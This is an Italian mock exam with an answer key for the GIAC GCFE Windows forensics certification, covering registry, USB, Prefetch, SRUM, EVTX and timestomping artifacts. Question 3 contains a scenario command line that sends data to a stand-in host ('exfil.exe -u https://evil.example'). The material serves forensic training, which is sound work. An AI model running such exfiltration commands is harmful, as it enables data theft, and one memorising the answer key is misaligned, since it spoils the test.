# GIAC GCFE — Mock Exam Completo (20 Domande & Scenari CyberLive con Soluzioni)

> **Istruzioni**: Simulazione ad alta difficoltà modellata sull'esame reale **GIAC GCFE (SANS FOR500)**. Include domande concettuali, lettura di output forensi e scenari pratici in stile **CyberLive**. Passing target consigliato: **≥ 15/20 (75%)**.

---

### Domanda 1 — Dirty Registry Hives & Transaction Logs
Durante un triage su una workstation Windows 11 acquisita live con KAPE, copi il file `NTUSER.DAT` dell'utente sospetto in una cartella separata senza portare con te `NTUSER.DAT.LOG1` e `NTUSER.DAT.LOG2`. Qual è il rischio forense più concreto?

- **A)** `NTUSER.DAT` risulterà cifrato con DPAPI e non potrà essere aperto da `Registry Explorer`.
- **B)** L'hive potrebbe essere "dirty" e mancare di modifiche recenti (es. chiavi `UserAssist`, `MountPoints2` o `RecentDocs` delle ultime ore/giorni) non ancora consolidate dal kernel.
- **C)** I timestamp delle chiavi Registro verranno visualizzati in Local Time anziché in UTC.
- **D)** Le chiavi `UserAssist` non saranno più decodificabili con ROT13.

**Risposta Corretta**: **B**
- **Spiegazione**: Da Windows 8.1/10/11, le modifiche al Registro vengono scritte prima nei Transaction Logs (`.LOG1`/`.LOG2`) e consolidate periodicamente nell'hive principale. Aprire un hive *dirty* senza effettuare il replay dei log (via `rla.exe` o `Registry Explorer`) causa la perdita di dati recenti.
- **Perché gli altri distrattori sono errati**: (A) `NTUSER.DAT` non è cifrato con DPAPI; (C) i timestamp *LastWrite* nel Registro sono sempre FILETIME UTC; (D) ROT13 è un cifrario a sostituzione statico indipendente dai transaction log.

---

### Domanda 2 — Determinazione del ControlSet Attivo
Analizzando un hive `SYSTEM` offline in `Registry Explorer`, noti la presenza di `ControlSet001` e `ControlSet002`, ma non vedi `CurrentControlSet`. Controllando `SYSTEM\Select`, leggi: `Current = 2`, `Default = 2`, `LastKnownGood = 1`, `Failed = 0`. Dove devi cercare le configurazioni attive al momento dell'acquisizione?

- **A)** `SYSTEM\ControlSet001`
- **B)** `SYSTEM\ControlSet002`
- **C)** `SOFTWARE\CurrentControlSet`
- **D)** `SYSTEM\ControlSet000`

**Risposta Corretta**: **B**
- **Spiegazione**: `CurrentControlSet` è un link simbolico creato solo a runtime dal kernel Windows. Offline, il valore `SYSTEM\Select\Current` indica quale `ControlSet` era attivo (`2` → `ControlSet002`).
- **Perché gli altri distrattori sono errati**: (A) `ControlSet001` era `LastKnownGood`, non quello attivo; (C) i ControlSet risiedono in `SYSTEM`, non in `SOFTWARE`; (D) `ControlSet000` non esiste.

---

### Domanda 3 — UserAssist vs BAM (Esecuzione CLI)
Un attaccante accede tramite RDP e apre `cmd.exe`, eseguendo `C:\Users\Public\exfil.exe -u https://evil.example`. Quale artefatto del Registro di Windows 10 (build 19045) fornirà **prova diretta di esecuzione** di `exfil.exe` con timestamp UTC e attribuzione al **SID** dell'utente?

- **A)** `NTUSER.DAT\...\Explorer\UserAssist\{CEBFF5CD-...}\Count`
- **B)** `SYSTEM\ControlSet001\Services\bam\State\UserSettings\<SID>`
- **C)** `UsrClass.dat\Local Settings\Software\Microsoft\Windows\Shell\MuiCache`
- **D)** `NTUSER.DAT\...\Explorer\TypedPaths`

**Risposta Corretta**: **B**
- **Spiegazione**: **BAM** (`Background Activity Moderator`) registra l'ultima esecuzione (timestamp FILETIME UTC) di **qualsiasi** eseguibile (sia GUI che CLI) sotto la chiave del **SID** utente che lo ha lanciato.
- **Perché gli altri distrattori sono errati**: (A) `UserAssist` registra **solo** esecuzioni avviate via Windows Explorer GUI, ignorando i comandi lanciati da `cmd.exe`; (C) `MUICache` non ha timestamp per singolo file né prova esecuzione CLI; (D) `TypedPaths` registra percorsi digitati nella barra indirizzi di Explorer.

---

### Domanda 4 — Shellbags e Cartelle Cancellate/Rete
Un sospetto nega di aver mai aperto la cartella `\\10.10.20.5\Finance_2026` e un archivio ZIP poi eliminato sul Desktop. Quale artefatto dimostra che l'utente ha **navigato** tali cartelle tramite Windows Explorer?

- **A)** `Amcache.hve`
- **B)** `Shellbags` in `UsrClass.dat` (`Local Settings\Software\Microsoft\Windows\Shell\BagMRU`)
- **C)** `C:\Windows\Prefetch\EXPLORER.EXE-*.pf`
- **D)** `SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList`

**Risposta Corretta**: **B**
- **Spiegazione**: Gli **Shellbags** in `UsrClass.dat` (e legacy in `NTUSER.DAT`) memorizzano le impostazioni di visualizzazione per ogni cartella navigata in Explorer, incluse **network share SMB**, **cartelle su USB**, **archivi ZIP** e cartelle successivamente cancellate.
- **Perché gli altri distrattori sono errati**: (A) `Amcache` traccia file eseguibili/driver/app, non navigazione cartelle; (C) il Prefetch di `explorer.exe` cattura solo i primi 10 secondi dall'avvio della shell; (D) `ProfileList` mappa solo i SID ai profili locali.

---

### Domanda 5 — USB Serial Number Univoco vs Generato da Windows
Ispezionando `SYSTEM\ControlSet001\Enum\USBSTOR` trovi due dispositivi:
1. `Disk&Ven_Kingston&Prod_DataTraveler&Rev_1.00\7&2f8a19c3&0`
2. `Disk&Ven_SanDisk&Prod_Ultra&Rev_1.00\4C530001230415112345&0`

Cosa puoi concludere forensicamente?

- **A)** Entrambi hanno un numero di serie hardware univoco del produttore.
- **B)** Il dispositivo Kingston **non** ha un seriale hardware univoco (generato da Windows); il SanDisk **ha** un seriale hardware univoco.
- **C)** Il dispositivo SanDisk è un falso positivo perché termina con `&0`.
- **D)** Il prefisso `7&` indica che la chiavetta Kingston è stata collegata 7 volte.

**Risposta Corretta**: **B**
- **Spiegazione**: Quando il **secondo carattere** dell'istanza USBSTOR è **`&`** (es. `7&2f8a19c3&0`), il dispositivo non ha fornito un `iSerialNumber` hardware e Windows ne ha generato uno localmente. Nel caso SanDisk, `&0` finale è solo il suffisso LUN standard aggiunto da Windows a un seriale hardware reale (`4C530001230415112345`).
- **Perché gli altri distrattori sono errati**: (A), (C), (D) fraintendono il significato di `&` in seconda posizione e del suffisso `&0`.

---

### Domanda 6 — Correlazione USB & Fuso Orario (`SetupAPI.dev.log`)
Su una macchina con `ActiveTimeBias = -120` (UTC+2), `C:\Windows\inf\setupapi.dev.log` riporta:
`>>> Section start 2026/06/01 11:30:00.000` per l'installazione di una chiavetta USB.
Quale timestamp UTC ti aspetti di trovare nella chiave `Properties\{83da6326-97a6-4088-9453-a1923f573b29}\0064` dello stesso dispositivo?

- **A)** `2026-06-01 13:30:00 UTC`
- **B)** `2026-06-01 11:30:00 UTC`
- **C)** `2026-06-01 09:30:00 UTC`
- **D)** La chiave `0064` registra l'ultima rimozione, non la prima installazione.

**Risposta Corretta**: **C**
- **Spiegazione**: `setupapi.dev.log` scrive in **Local Time** (`11:30:00` UTC+2), mentre `Properties\{83da6326...}\0064` (First Install Date) è in **UTC**. Sottraendo 2 ore (o applicando `ActiveTimeBias = -120` minuti) si ottiene **`09:30:00 UTC`**.
- **Perché gli altri distrattori sono errati**: (A) aggiunge invece di sottrarre l'offset; (B) ignora che `setupapi.dev.log` è in Local Time; (D) `0064` è First Install (`0066` Last Arrival, `0067` Last Removal).

---

### Domanda 7 — Attribuzione Utente di una Chiavetta USB
Hai identificato in `SYSTEM\MountedDevices` che la chiavetta USB incriminata corrisponde al GUID `\??\Volume{a1b2c3d4-1111-2222-3333-444455556666}`. Quale chiave conferma che è stata montata durante la sessione dell'utente **Bob**?

- **A)** `SYSTEM\ControlSet001\Enum\USBSTOR\...\Bob`
- **B)** `C:\Users\Bob\NTUSER.DAT\Software\Microsoft\Windows\CurrentVersion\Explorer\MountPoints2\{a1b2c3d4-1111-2222-3333-444455556666}`
- **C)** `SOFTWARE\Microsoft\Windows NT\CurrentVersion\EMDMgmt\Bob`
- **D)** `C:\Users\Bob\UsrClass.dat\MountPoints2`

**Risposta Corretta**: **B**
- **Spiegazione**: La chiave **`MountPoints2`** all'interno del file **`NTUSER.DAT`** specifico di un utente registra i `{Volume-GUID}` (e le share di rete `##Server#Share`) montati mentre quell'utente era loggato.
- **Perché gli altri distrattori sono errati**: (A) e (C) sono hive di sistema senza suddivisione per utente; (D) `MountPoints2` si trova in `NTUSER.DAT`, non in `UsrClass.dat`.

---

### Domanda 8 — Anatomia dei File `.lnk` (Timestamps & TrackerDataBlock)
Analizzando `Report_Q3.pdf.lnk` (dalla cartella `Recent` di Alice) con `LECmd.exe`, rilevi:
- `Source Created`: `2026-05-10 08:15:00 UTC`
- `Source Modified`: `2026-05-12 16:40:00 UTC`
- `Target Created`: `2026-05-01 10:00:00 UTC`
- `Machine ID`: `LAPTOP-CFO`

Quale affermazione è corretta?

- **A)** Alice ha aperto `Report_Q3.pdf` per la prima volta il `2026-05-01` e l'ultima volta il `2026-05-10`.
- **B)** Alice ha aperto `Report_Q3.pdf` per la prima volta il `2026-05-10 08:15:00 UTC` e l'ultima volta il `2026-05-12 16:40:00 UTC`; il file originale era stato creato su `LAPTOP-CFO` il `2026-05-01`.
- **C)** `Machine ID` indica sempre il nome del computer di Alice.
- **D)** Il file `.lnk` non contiene il Volume Serial Number del disco target.

**Risposta Corretta**: **B**
- **Spiegazione**: I timestamp del file `.lnk` stesso (`Source Created` / `Source Modified`) indicano rispettivamente la **prima** e l'**ultima apertura** del target da parte dell'utente. I timestamp interni (`Target Created`) e il `TrackerDataBlock` (`Machine ID`) descrivono il **file target** e la macchina su cui risiedeva/è stato creato.
- **Perché gli altri distrattori sono errati**: (A) confonde target timestamps e source timestamps; (C) `Machine ID` è il NetBIOS host del file target (es. un file server o un altro PC); (D) i `.lnk` contengono il VSN nel `VolumeID`.

---

### Domanda 9 — Recycle Bin `$I` Orfano
Durante l'analisi di `C:\$Recycle.Bin\S-1-5-21-...-1005\`, `RBCmd.exe` trova il file `$I7K9L2M.zip` (dimensione 98 byte, header `0x02`) ma nessun file `$R7K9L2M.zip` corrispondente. Cosa puoi comunque determinare con certezza?

- **A)** Il contenuto interno dell'archivio ZIP originale.
- **B)** Il percorso originale completo, la dimensione originale in byte, l'esatta data/ora UTC di spostamento nel Cestino e il SID dell'utente che lo ha cancellato.
- **C)** Che il file è stato eliminato usando `Shift + Canc`.
- **D)** Che il file risiedeva originariamente su una chiavetta USB FAT32.

**Risposta Corretta**: **B**
- **Spiegazione**: Il file **`$I`** contiene i metadati di cancellazione (Version, Original File Size, Deletion FILETIME UTC, Original Path UTF-16LE), e la cartella padre indica il **SID** dell'utente. Anche senza `$R` (es. dopo svuotamento del Cestino con `$I` residuo/recuperato), tutti questi metadati sono intatti.
- **Perché gli altri distrattori sono errati**: (A) il contenuto era in `$R`; (C) `Shift+Canc` bypassa completamente il Cestino (nessun `$I`/`$R`); (D) le chiavette USB rimovibili non inviano file a `C:\$Recycle.Bin`.

---

### Domanda 10 — Prefetch: Due Hash Diversi per lo Stesso Nome Eseguibile
In `C:\Windows\Prefetch\` trovi sia `POWERSHELL.EXE-0A1B2C3D.pf` sia `POWERSHELL.EXE-9F8E7D6C.pf`. Inoltre il file inizia con i byte `4D 41 4D 04` (`MAM\x04`). Cosa significa?

- **A)** Uno dei due file è corrotto perché i file Prefetch validi iniziano sempre con `SCCA`.
- **B)** `powershell.exe` è stato eseguito da due percorsi diversi (es. `System32` e `SysWOW64`), e il prefisso `MAM\x04` indica un file Prefetch compresso (XPRESS Huffman) di Windows 10/11.
- **C)** Windows crea un nuovo file `.pf` ogni volta che il `RunCount` supera 8 esecuzioni.
- **D)** `powershell.exe` è stato eseguito da due utenti diversi nello stesso percorso.

**Risposta Corretta**: **B**
- **Spiegazione**: L'hash a 8 caratteri nel nome `.pf` dipende dal **percorso completo dell'eseguibile** (per processi standard). Eseguire la versione 64-bit (`System32`) e 32-bit (`SysWOW64`), o una copia in `C:\Temp`, produce due hash diversi. Su Windows 10/11 i `.pf` sono compressi con header **`MAM\x04`**.
- **Perché gli altri distrattori sono errati**: (A) `SCCA` è solo per `.pf` non compressi (Win XP/7/8); (C) `RunCount` si incrementa nello stesso file `.pf`; (D) l'hash Prefetch non include il SID utente.

---

### Domanda 11 — Shimcache (`AppCompatCache`) su Windows 10/11
Eseguendo `AppCompatCacheParser.exe` sull'hive `SYSTEM` di una macchina Windows 10, trovi `C:\Users\Public\scanner.exe` in **Position 4** con timestamp `2021-04-15 12:00:00 UTC`. Quale interpretazione è **corretta**?

- **A)** `scanner.exe` è stato sicuramente eseguito il `2021-04-15 12:00:00 UTC`.
- **B)** Il timestamp `2021-04-15 12:00:00 UTC` è il **`$STANDARD_INFORMATION` Last Modified Time** del file; su Windows 10 lo Shimcache **non** prova da solo l'esecuzione, ma la Position 4 indica che è stato interagito/inserito in cache molto di recente (prima dell'ultimo shutdown).
- **C)** La Position 4 significa che il file è stato eseguito esattamente 4 volte.
- **D)** Lo Shimcache viene scritto su disco in tempo reale ad ogni esecuzione del programma.

**Risposta Corretta**: **B**
- **Spiegazione**: Su Windows 10/11, lo Shimcache (signature `10ts`) **non ha Execution Flag**, salva il **`$SI` Modified Time** del file (non l'ora di esecuzione!), e viene scaricato su disco **solo allo shutdown/reboot**. Tuttavia l'ordine (Position 0 = più recente) indica la sequenza temporale di inserimento in cache.
- **Perché gli altri distrattori sono errati**: (A), (C), (D) sono i 3 miti classici testati come trappole nell'esame GCFE.

---

### Domanda 12 — Amcache.hve & Identificazione Malware tramite Hash
Hai trovato un binario sospetto cancellato dal disco (`C:\Temp\update.exe`), ma hai acquisito `C:\Windows\AppCompat\Programs\Amcache.hve` da un sistema Windows 10 22H2. Quale informazione crittografica puoi estrarre da `Root\InventoryApplicationFile` per cercare il file su VirusTotal?

- **A)** Hash MD5 completo del file.
- **B)** Hash **SHA-1** del file (campo `FileId`, rimuovendo i primi 4 zeri `0000`).
- **C)** Hash SHA-256 completo del file.
- **D)** Amcache non memorizza hash dei file, solo il percorso e il `Publisher`.

**Risposta Corretta**: **B**
- **Spiegazione**: `Amcache.hve` (chiave `InventoryApplicationFile` su Win 10 1709+/Win 11) memorizza l'hash **SHA-1** del file nel campo `FileId` preceduto da `0000` (es. `0000<40_hex_chars>`). `AmcacheParser.exe` estrae direttamente lo SHA-1 pulito.
- **Perché gli altri distrattori sono errati**: (A) e (C) Amcache usa SHA-1, non MD5 né SHA-256; (D) falso.

---

### Domanda 13 — SRUM (`SRUDB.dat`) & Esfiltrazione Dati
Un insider ha usato `rclone.exe` per caricare archivi riservati su un bucket esterno, poi ha cancellato `rclone.exe` e svuotato i log di Windows. Non ci sono firewall/proxy log disponibili. Quale artefatto nativo di Windows 10/11 può comunque provare **quanti byte** sono stati inviati da `rclone.exe` e da **quale utente** fino a 30–60 giorni dopo?

- **A)** `C:\Windows\Prefetch\RCLONE.EXE-*.pf`
- **B)** `C:\Windows\System32\sru\SRUDB.dat` (tabella **Network Data Usage Monitor** `{973F5D5C-1D90-4944-BE8E-24B94231A174}`)
- **C)** `SYSTEM\ControlSet001\Services\bam`
- **D)** `C:\Windows\AppCompat\Programs\Amcache.hve`

**Risposta Corretta**: **B**
- **Spiegazione**: **SRUM** (`SRUDB.dat`) mantiene per 30–60 giorni le metriche orarie di rete (`BytesSent`, `BytesRecvd`), il percorso dell'eseguibile (`AppId`) e il **SID dell'utente (`UserId`)**, anche se il binario viene eliminato.
- **Perché gli altri distrattori sono errati**: (A), (C), (D) non tracciano statistiche di traffico di rete (`BytesSent`/`BytesRecvd`).

---

### Domanda 14 — Persistenza Fileless tramite WMI
Durante l'analisi di `Microsoft-Windows-WMI-Activity/Operational.evtx`, noti un **Event ID `5861`** che riferisce un `CommandLineEventConsumer` associato a un `__EventFilter`. Dove risiedono i dati binari persistenti di questa sottoscrizione WMI su disco per l'analisi offline?

- **A)** `C:\Windows\System32\Tasks\`
- **B)** `C:\Windows\System32\wbem\Repository\OBJECTS.DATA`
- **C)** `SYSTEM\ControlSet001\Services\Winmgmt`
- **D)** `C:\Windows\System32\winevt\Logs\WMI.evtx`

**Risposta Corretta**: **B**
- **Spiegazione**: Le **WMI Permanent Event Subscriptions** (`__EventFilter`, `__EventConsumer`, `__FilterToConsumerBinding`) sono memorizzate nel database CIM repository in **`C:\Windows\System32\wbem\Repository\OBJECTS.DATA`** (analizzabile offline con `PyWMIPersistenceFinder.py`).
- **Perché gli altri distrattori sono errati**: (A) è per Scheduled Tasks; (C) è solo la chiave di configurazione del servizio WMI; (D) non è il repository CIM.

---

### Domanda 15 — Browser Forensics: Conversione Timestamp Chrome vs Firefox
Stai scrivendo una query SQLite per estrarre le visite da un database Chrome `History` e da un database Firefox `places.sqlite`. Quale coppia di formule di conversione in UTC è corretta?

- **A)** Chrome: `datetime(visit_time / 1000000, 'unixepoch')` | Firefox: `datetime((visit_date / 1000000) - 11644473600, 'unixepoch')`
- **B)** Chrome: `datetime((visit_time / 1000000) - 11644473600, 'unixepoch')` | Firefox: `datetime(visit_date / 1000000, 'unixepoch')`
- **C)** Entrambi usano Windows FILETIME (100ns dal 1601) e richiedono `/ 10000000 - 11644473600`.
- **D)** Entrambi usano Unix Epoch in secondi senza alcuna divisione.

**Risposta Corretta**: **B**
- **Spiegazione**: Chrome/Edge usano **WebKit Epoch** (microsecondi dal `1601-01-01`, quindi `/ 1000000 - 11644473600`). Firefox usa **PRTime** (microsecondi dal `1970-01-01`, quindi solo `/ 1000000`).
- **Perché gli altri distrattori sono errati**: (A) inverte i due browser; (C) confonde microsecondi con 100-nanosecondi (FILETIME); (D) falso.

---

### Domanda 16 — Mark of the Web (`Zone.Identifier` ADS)
Un dipendente scarica `fattura.zip` tramite Microsoft Edge su un disco NTFS, poi svuota completamente la cronologia del browser. Ispezionando `fattura.zip:Zone.Identifier`, leggi:
```text
[ZoneTransfer]
ZoneId=3
HostUrl=https://files.external-drop.example/fattura.zip
```
Cosa succede a questo artefatto se il file viene copiato su una chiavetta USB formattata **FAT32**?

- **A)** L'ADS `Zone.Identifier` viene preservato intatto sulla chiavetta FAT32.
- **B)** L'ADS `Zone.Identifier` viene **perso**, poiché FAT32 (e exFAT) non supportano gli Alternate Data Streams NTFS.
- **C)** `ZoneId` cambia automaticamente da `3` a `1` (Local Intranet).
- **D)** Windows impedisce la copia di file con `ZoneId=3` su volumi FAT32.

**Risposta Corretta**: **B**
- **Spiegazione**: Gli **Alternate Data Streams (ADS)** sono una caratteristica nativa del filesystem **NTFS**. Spostando o copiando un file su **FAT32** o **exFAT**, l'ADS `Zone.Identifier` (e quindi `HostUrl`/`ReferrerUrl`) viene eliminato.
- **Perché gli altri distrattori sono errati**: (A), (C), (D) non corrispondono al comportamento del filesystem FAT32 su Windows.

---

### Domanda 17 — Outlook Attachments & Email Headers
Un utente ha aperto un allegato malevolo direttamente da Microsoft Outlook (doppio click senza cliccare "Salva con nome") e successivamente ha eliminato l'email dal server Exchange. Dove dovresti cercare una copia residua dell'allegato sul disco locale?

- **A)** `C:\Users\<user>\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\<8_char_folder>\`
- **B)** `C:\Windows\System32\Spool\Outlook\`
- **C)** `C:\Users\<user>\AppData\Roaming\Microsoft\Windows\Recent\Outlook\`
- **D)** `C:\ProgramData\Microsoft\Exchange\Attachments\`

**Risposta Corretta**: **A**
- **Spiegazione**: Quando un utente apre un allegato direttamente in Outlook, il client lo estrae nella directory temporanea nascosta **`Content.Outlook\<8_char_random>\`** sotto `INetCache` (o `Temporary Internet Files`).
- **Perché gli altri distrattori sono errati**: (B), (C), (D) non sono i percorsi usati da Outlook per la cache temporanea degli allegati.

---

### Domanda 18 — EVTX: Correlazione RDP e Riconnessione Sessione (CyberLive Scenario)
Esaminando `Security.evtx` e `TerminalServices-LocalSessionManager/Operational.evtx` trovi:
- `22:01:14 UTC` — Security `4624` (`LogonType=10`, User=`svc_admin`, IP=`203.0.113.10`)
- `22:01:15 UTC` — LocalSessionManager `21` (`SessionID=2`, IP=`203.0.113.10`)
- `22:10:00 UTC` — LocalSessionManager `24` (`SessionID=2`, Disconnected)
- `22:30:05 UTC` — Security `4624` (`LogonType=7`, User=`svc_admin`, IP=`203.0.113.10`)
- `22:30:06 UTC` — LocalSessionManager `25` (`SessionID=2`, Reconnection Succeeded)

Perché alle `22:30:05 UTC` appare **`LogonType=7`** invece di `LogonType=10` pur trattandosi di un accesso RDP da IP remoto?

- **A)** Perché l'attaccante si è loggato fisicamente alla console locale alle 22:30.
- **B)** Perché l'attaccante si è **riconnesso a una sessione RDP disconnessa ma ancora attiva (`SessionID=2`)**, operazione che Windows registra come `LogonType=7` (Unlock) in `Security.evtx` e Event ID `25` in `LocalSessionManager`.
- **C)** Perché `Security.evtx` è stato manomesso.
- **D)** Perché NLA era disabilitato durante il secondo accesso.

**Risposta Corretta**: **B**
- **Spiegazione**: Su Windows, una **nuova** sessione RDP genera `LogonType=10` + LSM `21`, mentre la **riconnessione** a una sessione RDP esistente (precedentemente disconnessa con LSM `24`) genera **`LogonType=7` (Unlock)** in `Security.evtx` e **Event ID `25`** in `LocalSessionManager`.
- **Perché gli altri distrattori sono errati**: (A) la presenza dell'IP remoto `203.0.113.10` e di LSM `25` esclude la console fisica; (C) e (D) sono errati.

---

### Domanda 19 — NTFS `$MFT` Timestomping Detection (CyberLive Scenario)
Dall'output di `MFTECmd.exe` sul file `C:\Windows\Temp\svchost_upd.exe` rilevi:
- `$STANDARD_INFORMATION Created`: `2020-01-01 00:00:00.0000000`
- `$STANDARD_INFORMATION Modified`: `2020-01-01 00:00:00.0000000`
- `$FILE_NAME Created`: `2026-05-12 21:44:12.7381924`
- `$FILE_NAME Modified`: `2026-05-12 21:44:12.7381924`

Qual è la conclusione forense più accurata?

- **A)** È il comportamento normale di un file copiato da una share di rete SMB.
- **B)** Il file ha subito **timestomping** sull'attributo `$STANDARD_INFORMATION` (retrodatato al 2020 con nanosecondi azzerati); la creazione reale del file sul volume NTFS è avvenuta il **`2026-05-12 21:44:12 UTC`** (`$FILE_NAME`).
- **C)** Il file è stato creato davvero nel 2020 e poi rinominato nel 2026.
- **D)** L'attributo `$FILE_NAME` è modificabile da qualsiasi utente tramite PowerShell `Set-ItemProperty`, quindi non è affidabile.

**Risposta Corretta**: **B**
- **Spiegazione**: Quando **`$SI Created < $FN Created`** (specialmente con nanosecondi `.0000000` in `$SI`), è un classico indicatore di **timestomping**: i tool user-mode alterano `$STANDARD_INFORMATION` (visibile in Explorer), ma il kernel NTFS protegge `$FILE_NAME`.
- **Perché gli altri distrattori sono errati**: (A) una copia normale produce `$SI Modified < $SI Created`, ma `$SI Created == $FN Created`; (C) una semplice rinomina nella stessa directory non sposta `$FN Created` avanti di 6 anni rispetto a `$SI Created`; (D) PowerShell modifica `$SI`, non `$FN`.

---

### Domanda 20 — Super-Timeline Workflow con Plaso (`log2timeline.py` & `psort.py`)
Devi generare una Super-Timeline focalizzata esclusivamente sulla finestra temporale dell'incidente (`2026-05-12` tra le `12:00` e le `18:00` UTC) a partire da uno storage Plaso già creato (`/cases/host01.plaso`). Quale comando è corretto?

- **A)** `log2timeline.py -o l2tcsv -w /cases/slice.csv /cases/host01.plaso "date > '2026-05-12 12:00:00'"`
- **B)** `psort.py -o l2tcsv -w /cases/slice.csv /cases/host01.plaso "date > '2026-05-12 12:00:00' AND date < '2026-05-12 18:00:00'"`
- **C)** `MFTECmd.exe -f /cases/host01.plaso --csv /cases/slice.csv`
- **D)** `vshadowmount /cases/host01.plaso /cases/slice.csv`

**Risposta Corretta**: **B**
- **Spiegazione**: Nella suite Plaso, **`log2timeline.py`** estrae gli eventi dall'immagine disco creando il file `.plaso`, mentre **`psort.py`** ordina, filtra per finestra temporale (time-slicing) ed esporta nel formato richiesto (es. `-o l2tcsv -w output.csv`).
- **Perché gli altri distrattori sono errati**: (A) `log2timeline.py` non fa time-slicing/export da un file `.plaso`; (C) `MFTECmd` parsa `$MFT`/`$J`/`$Boot`, non file `.plaso`; (D) `vshadowmount` monta Volume Shadow Copies.
